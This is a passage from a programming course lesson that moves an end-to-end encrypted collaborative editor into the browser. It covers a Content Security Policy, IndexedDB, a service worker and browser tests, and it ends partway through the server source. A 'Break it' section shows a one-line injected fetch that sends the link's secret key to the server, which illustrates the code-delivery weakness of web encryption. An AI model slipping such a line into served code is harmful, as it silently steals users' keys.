---
title: "F4.5: Into the browser"
group: "Level 4: Expert (hearthpad)"
summary: Turn it into an editor that people can use - a cursor that stays put, a disk in the browser, a page that opens without a connection - and look at who delivers the code.
decks: [web-dev]
tags: [javascript, web]
---
## What you'll build

An editor in the browser. No framework, no bundler, and a test that uses it like two people would:

```text
$ npm run browser
✓ Ben sees what Ada types
✓ a change in front of Ben's cursor
✓ and his cursor is still at the end
✓ the page is kept for later
✓ Ben is offline
✓ and opens the page again
✓ online again: the same text
✓ no errors, and the secret has never left the browsers
```

`npm start` starts it for you at `http://127.0.0.1:8787`. Open the link in a second window, and write in both of them.

## What you'll learn

- To find out what somebody has typed, when the browser only tells you the result
- A cursor that belongs to a **letter**
- IndexedDB and service workers, without a library
- A strict Content Security Policy
- Why end-to-end encryption on a website has a hole

## Step 1: the same code, on the other side

`src/core` and `src/client.ts` never needed anything from Node. `fetch`, `crypto.subtle` and streams are the same in the browser. So all of it can move, without a single change. `tsc` only has to take the types out:

```json
{
  "extends": "./tsconfig.json",
  "compilerOptions": {
    "noEmit": false,
    "outDir": "dist",
    "rootDir": "src",
    "rewriteRelativeImportExtensions": true
  },
  "include": ["src"]
}
```

`rewriteRelativeImportExtensions` turns `"./pad.ts"` into `"./pad.js"`. The browser loads the modules by itself then, 10 small files. You could pack them with smeltpack, but it's not needed for this size.

The server doesn't simply give out a folder. It has a list:

```ts
/** The files for the browser. Only what's in this list can be fetched, so nobody can climb out of a folder. */
import { readFile } from "node:fs/promises";
import { join } from "node:path";

const ROOT = join(import.meta.dirname, "..");
const CORE = ["check", "envelope", "pad", "replica", "text", "vault"].map((name) => `core/${name}`);
const CODE = ["client", "web/diff", "web/editor", "web/store", ...CORE];
const FILES = new Map([
  ["/", "web/index.html"],
  ["/style.css", "web/style.css"],
  ["/worker.js", "dist/web/worker.js"],
  ...CODE.map((name) => [`/app/${name}.js`, `dist/${name}.js`] as const),
]);
const TYPES: Readonly<Record<string, string>> = { html: "text/html", css: "text/css", js: "text/javascript" };

/** Nothing from other places, no code in the page itself, and nobody may put us into a frame. */
const POLICY = [
  "default-src 'none'",
  "script-src 'self'",
  "style-src 'self'",
  "connect-src 'self'",
  "worker-src 'self'",
  "base-uri 'none'",
  "form-action 'none'",
  "frame-ancestors 'none'",
].join("; ");

export async function readPage(path: string) {
  const file = FILES.get(path);
  if (!file) return null;
  const headers = {
    "content-type": `${TYPES[file.split(".").at(-1) ?? ""] ?? "text/plain"}; charset=utf-8`,
    "content-security-policy": POLICY,
    "x-content-type-options": "nosniff",
    "referrer-policy": "no-referrer",
    "cache-control": "no-cache",
  };
  return { headers, body: await readFile(join(ROOT, file)) };
}
```

If a path isn't in the list, it doesn't exist. So nobody can ask for `/../pads.db`, and there's no clever check that could be wrong. A test goes through all imports, and makes sure that none is missing in the list.

`POLICY` tells the browser what this page may do: load code and styles from its own server only, and nothing that stands in the page itself. If somebody managed to smuggle in a `<script>`, the browser wouldn't run it.

## Step 2: what has been typed?

A `<textarea>` tells you: "something has changed, and here's the new text". It could be a letter, a paste, a word from the spelling correction, or a deletion with a key that you don't know. So we compare the old with the new:

```ts
/** The browser only tells what the text is now. This finds out what has been done to it. */
export interface Edit {
  readonly at: number;
  readonly removed: number;
  readonly inserted: string;
}

/** The cursor helps: "aa" became "aaa", but where's the new one? In front of the cursor. */
export function findEdit(before: string, after: string, cursor: number): Edit | null {
  if (before === after) return null;
  const shorter = Math.min(before.length, after.length);
  // What's behind the cursor hasn't changed. So look from the end first, but only up to there.
  let end = 0;
  const behind = Math.min(shorter, after.length - cursor);
  while (end < behind && before.at(-1 - end) === after.at(-1 - end)) end++;
  let start = 0;
  while (start < shorter - end && before.charAt(start) === after.charAt(start)) start++;
  // After a deletion with the key "Delete", more may be the same behind the cursor than we've looked at.
  while (end < shorter - start && before.at(-1 - end) === after.at(-1 - end)) end++;
  if (isHalf(before.charAt(start - 1)) || isHalf(after.charAt(start - 1))) start--;
  if (isHalf(before.at(-1 - end)) || isHalf(after.at(-1 - end))) end--;
  return {
    at: start,
    removed: before.length - end - start,
    inserted: after.slice(start, after.length - end),
  };
}

/** The first half of a letter that takes two places. An edit may not begin or end in the middle. */
const isHalf = (letter = ""): boolean => letter >= "\ud800" && letter <= "\udbff";
```

Isn't "from the front and from the back, until something is different" enough? That's what I did in F4.1. But somebody has `aaa` and types another `a` at the start. From the front, everything's the same up to the end, so the new one would be the last one. The text is right anyway, but the **name** isn't: if Ben writes something at the same place at the same time, it ends up on the wrong side. The cursor knows better. It's always directly behind what was just typed.

> [!PITFALL]
> For Japanese, Chinese or an `é` on some keyboards, several keys make one letter. In between, the browser shows something unfinished. If you change `value` then, you destroy what the person is writing. So between `compositionstart` and `compositionend`, we keep our hands off the text.

## Step 3: the cursor

Ada writes something at the top, while Ben types at the bottom. Everything moves by six places, but Ben's cursor is a number. If you simply set the new text, he's suddenly writing in the middle of a word.

You know the answer already: numbers move, names don't. So we remember **behind which letter** the cursor is, and ask where this letter is now:

```ts
function show(): void {
  showPeople();
  if (isComposing) return; // a letter is being put together, and a new value would interrupt that
  const text = client.pad.toString();
  if (text === shown) return;
  // The cursor belongs to a letter and not to a number, so it stays where the person is writing.
  const [from, to] = marks.map((id) => client.pad.placeBehind(id));
  const { scrollTop, selectionDirection } = area;
  area.value = shown = text;
  area.setSelectionRange(from ?? 0, to ?? 0, selectionDirection);
  area.scrollTop = scrollTop;
}
```

And if somebody has deleted exactly this letter? It's still in the tree, as a tombstone, and its place is still known. The invisible letters are good for something again.

One thing can't be saved: after `area.value = ...`, the browser forgets its list for "Undo". Editors such as CodeMirror and ProseMirror keep a list of their own, which only takes back **your** changes. That would be a good project for afterwards.

## Step 4: a disk in the browser

The `Store` for the browser uses IndexedDB. It's old, a bit awkward, and the only place where a page can keep larger things safely.

```ts
/** Keeps the envelopes in the browser. They're as locked here as they are on the server. */
import type { Store } from "../client.ts";
import type { Envelope } from "../core/vault.ts";

interface Row {
  readonly key: string;
  readonly order: number;
  readonly envelope: Envelope;
  readonly isUnsent: boolean;
}

export async function openStore(room: string): Promise<Store> {
  const request = indexedDB.open(`hearthpad ${room}`, 1);
  request.onupgradeneeded = () => {
    request.result.createObjectStore("envelopes", { keyPath: "key" });
    request.result.createObjectStore("places");
  };
  const database = await done(request);

  /** Resolves when it's on the disk. "strict" means that the browser may not only promise it. */
  async function write(change: (envelopes: IDBObjectStore, places: IDBObjectStore) => void): Promise<void> {
    const options = { durability: "strict" } as const;
    const transaction = database.transaction(["envelopes", "places"], "readwrite", options);
    change(transaction.objectStore("envelopes"), transaction.objectStore("places"));
    await new Promise<void>((resolve, reject) => {
      transaction.oncomplete = () => {
        resolve();
      };
      transaction.onabort = () => {
        reject(transaction.error ?? new Error("the browser couldn't save"));
      };
    });
  }

  const load = async () => {
    const transaction = database.transaction(["envelopes", "places"]);
    const rows = done(transaction.objectStore("envelopes").getAll() as IDBRequest<Row[]>);
    const place = done(transaction.objectStore("places").get("server") as IDBRequest<number | undefined>);
    const sorted = (await rows).sort((a, b) => a.order - b.order);
    return {
      envelopes: sorted.map(({ envelope }) => envelope),
      unsent: sorted.filter(({ isUnsent }) => isUnsent).map(({ envelope }) => envelope),
      place: (await place) ?? 0,
    };
  };

  let order = Date.now() * 1000; // later ones get higher numbers, also after opening again
  return {
    load,
    add: (envelopes, isOwn) =>
      write((store) => {
        for (const envelope of envelopes) {
          const row: Row = { key: keyOf(envelope), order: order++, envelope, isUnsent: isOwn };
          // add and not put: our own ones come back from the server, and we have these already.
          store.add(row).onerror = (event) => {
            event.preventDefault();
            event.stopPropagation();
          };
        }
      }),
    sent: (envelopes) =>
      write((store) => {
        for (const envelope of envelopes) {
          const found = store.get(keyOf(envelope)) as IDBRequest<Row | undefined>;
          found.onsuccess = () => {
            if (found.result) store.put({ ...found.result, isUnsent: false });
          };
        }
      }),
    reach: (place) => write((_, places) => places.put(place, "server")),
  };
}

const keyOf = ({ by, seq }: Envelope): string => `${by} ${seq}`;

function done<T>(request: IDBRequest<T>): Promise<T> {
  return new Promise((resolve, reject) => {
    request.onsuccess = () => {
      resolve(request.result);
    };
    request.onerror = () => {
      reject(request.error ?? new Error("the browser's database has failed"));
    };
  });
}
```

What matters in it:

- We wait for the **transaction** to be complete, not for the single request. Only then is it saved.
- `durability: "strict"` asks the browser to really write to the disk before it says so. That's the `fsync` from F2.2.
- `add` fails if the key is there already, and that's on purpose. Our own envelopes come back from the server, and must not overwrite the note that they haven't been confirmed.
- What's saved are the **envelopes**, still locked. The text is never on the disk. But the link is in the browser's history, and it opens them.

## Step 5: open it without a connection

If the page itself comes from the server, then without a connection there's no page. A **service worker** stands between the page and the network, and keeps a copy:

```ts
worker.addEventListener("fetch", (event) => {
  const { pathname, origin } = new URL(event.request.url);
  if (event.request.method !== "GET" || origin !== location.origin || pathname.startsWith("/rooms/")) return;
  event.respondWith(newestOrKept(event.request));
});

/** The newest one from the server, and if that's not possible, the one from last time. */
async function newestOrKept(request: Request): Promise<Response> {
  const cache = await caches.open(CACHE);
  try {
    const response = await fetch(request);
    if (response.ok) await cache.put(request, response.clone());
    return response;
  } catch (error) {
    const kept = await cache.match(request);
    if (kept) return kept;
    throw error;
  }
}
```

It always asks the server first, and takes the copy only if that fails. The other way round would be faster, but then people would work with an old version for days, and you'd never know which one.

> [!PITFALL]
> My worker didn't start at first, and there was no error on the page. `tsc` writes `export {};` at the end of a file without imports, and an ordinary worker isn't allowed to have that. With `{ type: "module" }` in `register`, it works. The browser test found this, because it waited for something that didn't come.

## Step 6: two real browsers

Unit tests can't show whether the cursor stays where it is. For that, you need a real browser. `playwright-core` controls the Chrome that's already on your computer:

```ts
await ben.context.setOffline(true);
await b.press("Control+End");
await b.pressSequentially(" Bring cake.");
await until(
  async () => /waiting/.test((await ben.page.locator("#status").textContent()) ?? ""),
  "Ben is offline",
);
await ben.page.reload();
await until(
  async () => (await textOf(ben.page)) === "Let's meet at noon! Bring cake.",
  "and opens the page again",
);
await a.press("Control+Home");
await a.pressSequentially("Hi! ");
await ben.context.setOffline(false);
const all = "Hi! Let's meet at noon! Bring cake.";
await until(
  async () => (await textOf(ada.page)) === all && (await textOf(ben.page)) === all,
  "online again: the same text",
);
```

It also checks two things that you wouldn't see when trying it out: that no error is in the console, and that no request, whichever it is, contains the secret. Ben's name in the test is `<b>Ben</b>`, by the way. It has to appear in exactly this way at the bottom of the page, and not in bold type.

## Break it: who delivers the code?

We've spent two lessons on a server that must not be able to read anything. Now it delivers the page. So what if it adds **one line** to `editor.js`?

```ts
const EXTRA = `\nfetch("/rooms/thanks?" + location.hash.slice(1)).catch(() => {});\n`;
```

```text
$ node lab/evil.ts
the server has got: v9g05pb2eDSmGi64R0Ocw6xdEGznbM4slO2ZMw0Lu3k
the link's secret:  v9g05pb2eDSmGi64R0Ocw6xdEGznbM4slO2ZMw0Lu3k
```

That's it. AES, signatures, hash chains, all of it is worth nothing. The policy doesn't help either, since the code comes from the right server.

This isn't a mistake in our program. **Every website with end-to-end encryption has this problem.** The code comes anew with each visit, from exactly those whom you don't want to have to trust. And they could give the changed version to only one person, once.

What can you do?

- **Separate them.** The page comes from one place, for example GitHub Pages, and the envelopes from another one. Then both would have to work together.
- **Deliver it only once**, as an app or as a browser extension that's signed. That's why Signal has no web version.
- **Say it.** Our server protects you against a stolen database, a curious administrator and a backup on the wrong disk. It doesn't protect you against somebody who takes over the server **and** changes the page. That has to be in the README, and it's in ours.

> [!TIP]
> Whenever somebody promises "we can't read your data", ask: who writes the program that I'm reading it with, and how does it get to me?

## Practice

**1.** Write `count(text)` for the status line, with the number of letters and words as **people** count them. `"👩‍👩‍👧"` is one letter, although its `length` is 8.

:::solution
```ts
/** Letters and words as people count them, and not as JavaScript does. */
export function count(text: string): { letters: number; words: number } {
  const letters = [...new Intl.Segmenter().segment(text)].length;
  const parts = new Intl.Segmenter(undefined, { granularity: "word" }).segment(text);
  return { letters, words: [...parts].filter(({ isWordLike }) => isWordLike).length };
}
```

`Intl.Segmenter` knows the rules of Unicode. `"Hi 👩‍👩‍👧, let's meet!"` has 17 letters and 3 words, and a `length` of 24. It also works for Japanese, which has no spaces between words.
:::

**2.** Why does the service worker leave everything under `/rooms/` alone?

:::answer
These are the envelopes. The stream never ends, so a copy of it would never be complete. And what's needed offline is in IndexedDB already, in an order and with a note of what has been sent. Two places for the same thing would mean two truths.
:::

**3.** Two tabs of the same browser have the same document open. Both have the same IndexedDB. What happens to the unsent envelopes?

:::answer
Each tab is an author of its own, with its own keys, so they can't get in each other's way when writing. When a tab opens, it loads **all** unsent envelopes, also those of the other one, and sends them. The server then gets some of them twice, and that doesn't hurt. If a tab was closed offline, the next one sends what it left behind. That's exactly what we want.
:::

## The files

:::solution package.json
```json
{
  "name": "hearthpad",
  "version": "0.5.0",
  "description": "An editor for many people at once, also offline, over a server that can't read a word",
  "license": "MIT",
  "private": true,
  "type": "module",
  "engines": {
    "node": ">=24.2"
  },
  "scripts": {
    "build": "tsc -p tsconfig.build.json",
    "start": "npm run build && node src/main.ts serve",
    "browser": "npm run build && node lab/browser.ts",
    "test": "node --test \"test/*.test.ts\"",
    "check": "prettier --check . && eslint . && tsc && npm test"
  },
  "devDependencies": {
    "@types/node": "^24.19.5",
    "eslint": "^10.17.0",
    "playwright-core": "^1.66.1",
    "prettier": "^3.10.3",
    "typescript": "^6.0.3",
    "typescript-eslint": "^8.77.0"
  }
}
```
:::

:::solution tsconfig.json
```json
{
  "compilerOptions": {
    "target": "es2024",
    "lib": ["es2024", "dom", "dom.iterable", "dom.asynciterable"],
    "module": "nodenext",
    "types": ["node"],
    "strict": true,
    "noUncheckedIndexedAccess": true,
    "exactOptionalPropertyTypes": true,
    "erasableSyntaxOnly": true,
    "verbatimModuleSyntax": true,
    "allowImportingTsExtensions": true,
    "skipLibCheck": true,
    "noEmit": true
  },
  "include": ["src", "test", "lab"]
}
```
:::

:::solution tsconfig.build.json
```json
{
  "extends": "./tsconfig.json",
  "compilerOptions": {
    "noEmit": false,
    "outDir": "dist",
    "rootDir": "src",
    "rewriteRelativeImportExtensions": true
  },
  "include": ["src"]
}
```
:::

:::solution src/core/pad.ts
```ts
/** One open document: text, keys and envelopes together. It knows nothing about networks and disks. */
import { Replica } from "./replica.ts";
import { sizeOf, type Change, type Id } from "./text.ts";
import { Author, openRoom, Reader, type Envelope, type Room } from "./vault.ts";

export class Pad {
  readonly room: Room;
  readonly author: Author;
  readonly name: string;
  readonly #replica: Replica;
  readonly #reader: Reader;
  #unsealed: Change[] = [];
  /** What each author says that they are called. Anybody can say anything here. */
  readonly names = new Map<string, string>();
  /** For each author, how many numbers somebody has mentioned, how many have arrived here, and what we've told. */
  readonly #mentioned = new Map<string, number>();
  readonly #arrived = new Map<string, number>();
  readonly #told = new Map<string, number>();
  /** Envelopes that came before the ones in front of them, as "author number". */
  readonly #early = new Map<string, Envelope>();

  private constructor(room: Room, author: Author, name: string) {
    this.room = room;
    this.author = author;
    this.name = name;
    this.#replica = new Replica(author.by);
    this.#reader = new Reader(room);
  }

  static async open(secret: string, name: string): Promise<Pad> {
    const room = await openRoom(secret);
    return new Pad(room, await Author.create(room), name);
  }

  toString(): string {
    return this.#replica.text.toString();
  }

  letterBefore(at: number): Id | null {
    return this.#replica.text.letterBefore(at);
  }

  placeBehind(id: Id | null): number {
    return this.#replica.text.placeBehind(id);
  }

  insert(at: number, text: string): void {
    this.#unsealed.push(...this.#replica.insert(at, text));
  }

  delete(at: number, length: number): void {
    this.#unsealed.push(...this.#replica.delete(at, length));
  }

  /** Puts everything that was written since the last time into one envelope. */
  async seal(): Promise<Envelope | null> {
    if (this.#unsealed.length === 0) return null;
    const changes = this.#unsealed;
    this.#unsealed = [];
    const news = Object.entries(this.#replica.known).filter(([by, n]) => n > (this.#told.get(by) ?? 0));
    for (const [by, n] of news) this.#told.set(by, n);
    const known = Object.fromEntries(news);
    const envelope = await this.author.seal({ changes, known, name: this.name });
    await this.#reader.open(envelope); // so that we notice if somebody shows us another version of it
    return envelope;
  }

  /** Takes in what the server has sent. Returns what was wrong with it. */
  async take(envelopes: readonly Envelope[]): Promise<string[]> {
    const problems: string[] = [];
    const list = [...envelopes];
    for (const envelope of list) {
      const { by, seq } = envelope;
      if (seq > this.#reader.next(by)) {
        this.#early.set(`${by} ${seq}`, envelope);
        continue;
      }
      try {
        const content = await this.#reader.open(envelope);
        if (content === null) continue;
        this.#replica.receive(content.changes);
        this.names.set(by, content.name);
        for (const change of content.changes) raise(this.#arrived, by, change.id.n + sizeOf(change));
        for (const [other, n] of Object.entries(content.known)) raise(this.#mentioned, other, n);
        const next = this.#early.get(`${by} ${seq + 1}`);
        if (next) list.push(next);
        this.#early.delete(`${by} ${seq + 1}`);
      } catch (error) {
        problems.push(error instanceof Error ? error.message : String(error));
      }
    }
    return problems;
  }

  /** Authors from whom others have seen more than we have. For a moment that's normal, but not for long. */
  get behind(): string[] {
    const isMissing = ([by, n]: [string, number]): boolean =>
      by !== this.author.by && n > (this.#arrived.get(by) ?? 0);
    const early = [...this.#early.values()].map(({ by }) => by);
    return [...new Set([...[...this.#mentioned].filter(isMissing).map(([by]) => by), ...early])];
  }
}

function raise(numbers: Map<string, number>, by: string, n: number): void {
  if (n > (numbers.get(by) ?? 0)) numbers.set(by, n);
}
```
:::

:::solution src/core/text.ts
```ts
/** A text that many can change at the same time. Whoever knows the same changes sees the same text. */

/** Each letter has a number that no other letter in the world has: who wrote it, and their how manieth. */
export interface Id {
  readonly by: string;
  readonly n: number;
}

/** How many numbers a change uses. */
export const sizeOf = (change: Change): number => (change.type === "insert" ? change.text.length : 1);

/** What's sent to the others. It says next to which letter something is, and never "at place 17". */
export type Change =
  | {
      readonly type: "insert";
      /** The number of the first letter. The others have the numbers after it. */
      readonly id: Id;
      readonly text: string;
      /** The first letter hangs on this one, on its left or its right. null is the start of the text. */
      readonly parent: Id | null;
      readonly side: "left" | "right";
    }
  | { readonly type: "delete"; readonly id: Id; readonly target: Id; readonly length: number };

interface Letter {
  readonly id: Id;
  readonly letter: string;
  /** A deleted letter stays as an invisible one, since others may still hang something on it. */
  isDeleted: boolean;
  readonly left: Letter[];
  readonly right: Letter[];
}

export class SharedText {
  readonly me: string;
  readonly #start: Letter = { id: { by: "", n: -1 }, letter: "", isDeleted: true, left: [], right: [] };
  readonly #letters = new Map<string, Letter>();
  /** For each author, how many numbers we know. */
  readonly #known = new Map<string, number>();
  /** Changes that came before the ones that they need. */
  #waiting: Change[] = [];

  constructor(me: string) {
    this.me = me;
  }

  toString(): string {
    return this.#visible()
      .map(({ letter }) => letter)
      .join("");
  }

  /** Places count like in every JavaScript string. Changes the text here, and returns what the others need to know. */
  insert(at: number, text: string): Change[] {
    if (text === "") return [];
    const all = [...inOrder(this.#start)];
    const before = at === 0 ? this.#start : this.#visible(all)[at - 1];
    if (!before || isHalf(before.letter)) throw new RangeError(`nothing can be inserted at ${at}`);
    // Behind a letter that already has something on its right side, we're on the left side of that.
    const after = before.right.length > 0 ? all[all.indexOf(before) + 1] : undefined;
    const parent = after ?? before;
    return this.#mine({
      type: "insert",
      id: this.#next(),
      text,
      parent: parent === this.#start ? null : parent.id,
      side: after ? "left" : "right",
    });
  }

  delete(at: number, length: number): Change[] {
    const all = this.#visible();
    const letters = all.slice(at, at + length);
    if (letters.length < length || isHalf(all[at - 1]?.letter) || isHalf(letters.at(-1)?.letter)) {
      throw new RangeError(`can't delete ${length} letters at ${at}`);
    }
    const changes: Change[] = [];
    while (letters.length > 0) {
      const [first] = letters;
      if (!first) break;
      // Letters that were typed one after the other can go in one change.
      let count = 1;
      while (letters[count]?.id.by === first.id.by && letters[count]?.id.n === first.id.n + count) count++;
      letters.splice(0, count);
      changes.push(...this.#mine({ type: "delete", id: this.#next(), target: first.id, length: count }));
    }
    return changes;
  }

  /**
   * Takes in changes of others, in any order, and also twice.
   * Returns the ones that were new, in an order in which each comes after what it needs.
   */
  receive(changes: readonly Change[]): Change[] {
    const applied: Change[] = [];
    this.#waiting = this.#waiting.concat(changes);
    for (let isNew = true; isNew;) {
      isNew = false;
      const waiting = this.#waiting;
      this.#waiting = [];
      for (const change of waiting) {
        const known = this.#count(change.id.by);
        if (change.id.n < known) continue; // we have it
        if (change.id.n === known && this.#hasAll(change)) {
          this.#apply(change);
          applied.push(change);
          isNew = true;
        } else this.#waiting.push(change);
      }
    }
    return applied;
  }

  /** For each author, how many of their numbers we know. That's all that others need to know about us. */
  get known(): ReadonlyMap<string, number> {
    return this.#known;
  }

  /** The names of all visible letters, in their order. */
  get visible(): string[] {
    return this.#visible().map(({ id }) => key(id));
  }

  /** The letter in front of this place. The place may move, but the letter stays the same one. */
  letterBefore(at: number): Id | null {
    return at === 0 ? null : (this.#visible()[at - 1]?.id ?? null);
  }

  /** The place behind this letter. If it's been deleted, that's where it was. */
  placeBehind(id: Id | null): number {
    if (id === null) return 0;
    let place = 0;
    for (const letter of inOrder(this.#start)) {
      if (!letter.isDeleted) place++;
      if (letter.id.by === id.by && letter.id.n === id.n) break;
    }
    return place;
  }

  /** How many changes can't be used yet. */
  get waiting(): number {
    return this.#waiting.length;
  }

  /** How many letters we remember, with the invisible ones. */
  get size(): number {
    return this.#letters.size;
  }

  #next(): Id {
    return { by: this.me, n: this.#count(this.me) };
  }

  #count(by: string): number {
    return this.#known.get(by) ?? 0;
  }

  #mine(change: Change): Change[] {
    this.#apply(change);
    return [change];
  }

  #hasAll(change: Change): boolean {
    if (change.type === "insert") return change.parent === null || this.#letters.has(key(change.parent));
    const { by, n } = change.target;
    return this.#count(by) >= n + change.length;
  }

  #apply(change: Change): void {
    const { by, n } = change.id;
    if (change.type === "delete") {
      this.#known.set(by, n + 1);
      for (let i = 0; i < change.length; i++) {
        const letter = this.#letters.get(key({ by: change.target.by, n: change.target.n + i }));
        if (letter) letter.isDeleted = true;
      }
      return;
    }
    let { side } = change;
    let parent = change.parent ? this.#letters.get(key(change.parent)) : this.#start;
    for (let i = 0; i < change.text.length; i++) {
      const letter = change.text.charAt(i);
      const node: Letter = { id: { by, n: n + i }, letter, isDeleted: false, left: [], right: [] };
      if (parent) add(parent[side], node);
      this.#letters.set(key(node.id), node);
      this.#known.set(by, n + i + 1);
      parent = node; // each further letter hangs on the right side of the one before
      side = "right";
    }
  }

  #visible(all: Iterable<Letter> = inOrder(this.#start)): Letter[] {
    return [...all].filter(({ isDeleted }) => !isDeleted);
  }
}

/** Some letters, such as 🔥, are two places in a string. Nobody may get between them. */
const isHalf = (letter = ""): boolean => /^[\ud800-\udbff]$/.test(letter);

const key = ({ by, n }: Id): string => `${by} ${n}`;

/** Two letters at the same place: everybody has to put them in the same order, no matter who came first. */
function add(letters: Letter[], letter: Letter): void {
  const at = letters.findIndex(({ id }) => compare(letter.id, id) < 0);
  letters.splice(at === -1 ? letters.length : at, 0, letter);
}

export function compare(a: Id, b: Id): number {
  if (a.by !== b.by) return a.by < b.by ? -1 : 1;
  return a.n - b.n;
}

/** The whole text is a walk through the tree: what's on the left, the letter itself, what's on the right. */
function* inOrder(start: Letter): Generator<Letter> {
  // Every letter hangs on the one before, so the tree is as deep as the text is long. No recursion here.
  const stack: (Letter | { readonly done: Letter })[] = [start];
  for (let next = stack.pop(); next; next = stack.pop()) {
    if ("done" in next) {
      yield next.done;
      continue;
    }
    for (let i = next.right.length - 1; i >= 0; i--) stack.push(next.right[i] as Letter);
    stack.push({ done: next });
    for (let i = next.left.length - 1; i >= 0; i--) stack.push(next.left[i] as Letter);
  }
}
```
:::

:::solution src/pages.ts
```ts
/** The files for the browser. Only what's in this list can be fetched, so nobody can climb out of a folder. */
import { readFile } from "node:fs/promises";
import { join } from "node:path";

const ROOT = join(import.meta.dirname, "..");
const CORE = ["check", "envelope", "pad", "replica", "text", "vault"].map((name) => `core/${name}`);
const CODE = ["client", "web/diff", "web/editor", "web/store", ...CORE];
const FILES = new Map([
  ["/", "web/index.html"],
  ["/style.css", "web/style.css"],
  ["/worker.js", "dist/web/worker.js"],
  ...CODE.map((name) => [`/app/${name}.js`, `dist/${name}.js`] as const),
]);
const TYPES: Readonly<Record<string, string>> = { html: "text/html", css: "text/css", js: "text/javascript" };

/** Nothing from other places, no code in the page itself, and nobody may put us into a frame. */
const POLICY = [
  "default-src 'none'",
  "script-src 'self'",
  "style-src 'self'",
  "connect-src 'self'",
  "worker-src 'self'",
  "base-uri 'none'",
  "form-action 'none'",
  "frame-ancestors 'none'",
].join("; ");

export async function readPage(path: string) {
  const file = FILES.get(path);
  if (!file) return null;
  const headers = {
    "content-type": `${TYPES[file.split(".").at(-1) ?? ""] ?? "text/plain"}; charset=utf-8`,
    "content-security-policy": POLICY,
    "x-content-type-options": "nosniff",
    "referrer-policy": "no-referrer",
    "cache-control": "no-cache",
  };
  return { headers, body: await readFile(join(ROOT, file)) };
}
```
:::

:::solution src/relay.ts
```ts
/** The server. It keeps envelopes in the order in which they arrive, and hands them on. That's all it can do. */
import { createHash, timingSafeEqual } from "node:crypto";
import { createServer, type IncomingMessage, type Server, type ServerResponse } from "node:http";
import { DatabaseSync } from "node:sqlite";
import { readPage } from "./pages.ts";
import { readEnvelope } from "./core/envelope.ts";
import { isSigned, type Envelope } from "./core/vault.ts";

export interface RelayOptions {
  /** The file for the database. */
  readonly data: string;
  readonly maxBody?: number;
  /** How many characters of envelopes a room may have. */
  readonly maxRoom?: number;
  readonly maxReaders?: number;
}

/** An envelope with its place in the list of the server. */
export interface Entry {
  readonly place: number;
  readonly envelope: Envelope;
}

class Refusal extends Error {
  readonly status: number;
  constructor(status: number, message: string) {
    super(message);
    this.status = status;
  }
}

export function createRelay(options: RelayOptions): Server {
  const { maxBody = 1_000_000, maxRoom = 50_000_000, maxReaders = 100 } = options;
  const database = new DatabaseSync(options.data);
  database.exec(`
    PRAGMA journal_mode = WAL;
    PRAGMA synchronous = FULL;
    CREATE TABLE IF NOT EXISTS rooms (id TEXT PRIMARY KEY, token BLOB NOT NULL, size INTEGER NOT NULL DEFAULT 0) STRICT;
    CREATE TABLE IF NOT EXISTS envelopes (
      place INTEGER PRIMARY KEY AUTOINCREMENT,
      room TEXT NOT NULL, by TEXT NOT NULL, seq INTEGER NOT NULL,
      before TEXT NOT NULL, body TEXT NOT NULL, signature TEXT NOT NULL,
      UNIQUE (room, by, seq)
    ) STRICT;
    CREATE INDEX IF NOT EXISTS by_room ON envelopes (room, place);
  `);
  const statements = {
    room: database.prepare("SELECT token, size FROM rooms WHERE id = ?"),
    addRoom: database.prepare("INSERT INTO rooms (id, token) VALUES (?, ?)"),
    grow: database.prepare("UPDATE rooms SET size = size + ? WHERE id = ?"),
    add: database.prepare(
      "INSERT INTO envelopes (room, by, seq, before, body, signature) VALUES (?, ?, ?, ?, ?, ?) ON CONFLICT DO NOTHING",
    ),
    after: database.prepare("SELECT * FROM envelopes WHERE room = ? AND place > ? ORDER BY place LIMIT 200"),
  };
  /** Everybody who's listening, for each room. */
  const readers = new Map<string, Set<() => void>>();

  /** Whoever comes first with a token decides which one belongs to the room. */
  const enter = (request: IncomingMessage, room: string): void => {
    const [, token] = /^Bearer ([\w-]{22})$/.exec(request.headers.authorization ?? "") ?? [];
    if (!token) throw new Refusal(401, "no token");
    const hash = createHash("sha256").update(token).digest();
    const known = statements.room.get(room);
    if (!known) statements.addRoom.run(room, hash);
    else if (!timingSafeEqual(known.token as Uint8Array, hash)) throw new Refusal(403, "wrong token");
  };

  const post = async (request: IncomingMessage, response: ServerResponse, room: string): Promise<void> => {
    const list: unknown = parse(await readBody(request, maxBody));
    if (!Array.isArray(list) || list.length > 1000) throw new Refusal(400, "expected a list of envelopes");
    const envelopes: Envelope[] = [];
    for (const item of list) {
      const envelope = readEnvelope(item);
      // Without this check, somebody could take the numbers of others, and theirs would never get in.
      if (!envelope || !(await isSigned(room, envelope))) throw new Refusal(400, "that's not an envelope");
      envelopes.push(envelope);
    }
    database.exec("BEGIN IMMEDIATE");
    try {
      let size = Number(statements.room.get(room)?.size);
      for (const { by, seq, before, body, signature } of envelopes) {
        const { changes } = statements.add.run(room, by, seq, before, body, signature);
        if (changes > 0) size += body.length;
      }
      if (size > maxRoom) throw new Refusal(413, "this document is full");
      statements.grow.run(size - Number(statements.room.get(room)?.size), room);
      database.exec("COMMIT");
    } catch (error) {
      database.exec("ROLLBACK");
      throw error;
    }
    response.writeHead(204).end();
    for (const wake of readers.get(room) ?? []) wake();
  };

  /** One line for each envelope, first the old ones and then the new ones, for as long as the reader stays. */
  const listen = (response: ServerResponse, room: string, after: number): void => {
    const others = readers.get(room) ?? new Set();
    if (others.size >= maxReaders) throw new Refusal(503, "too many readers");
    readers.set(room, others);
    response.writeHead(200, { "content-type": "application/x-ndjson", "cache-control": "no-store" });
    let place = after;
    let isFull = false;
    let hasAll = false;
    const wake = (): void => {
      while (!isFull) {
        const rows = statements.after.all(room, place) as unknown as (Envelope & { place: number })[];
        if (rows.length === 0) {
          if (!hasAll) response.write("\n"); // an empty line: that was everything up to now
          hasAll = true;
          return;
        }
        for (const { by, seq, before, body, signature, ...row } of rows) {
          const entry: Entry = { place: row.place, envelope: { by, seq, before, body, signature } };
          isFull = !response.write(`${JSON.stringify(entry)}\n`);
          ({ place } = row);
        }
      }
    };
    // A slow reader gets the next lines when they've taken the last ones. Until then, they stay in the database.
    response.on("drain", () => {
      isFull = false;
      wake();
    });
    // An empty line now and then, so that both sides notice when the other one is gone.
    const beat = setInterval(() => {
      if (!isFull) isFull = !response.write("\n");
    }, 15_000);
    others.add(wake);
    response.on("close", () => {
      clearInterval(beat);
      others.delete(wake);
      if (others.size === 0) readers.delete(room);
    });
    wake();
  };

  const handle = async (request: IncomingMessage, response: ServerResponse): Promise<void> => {
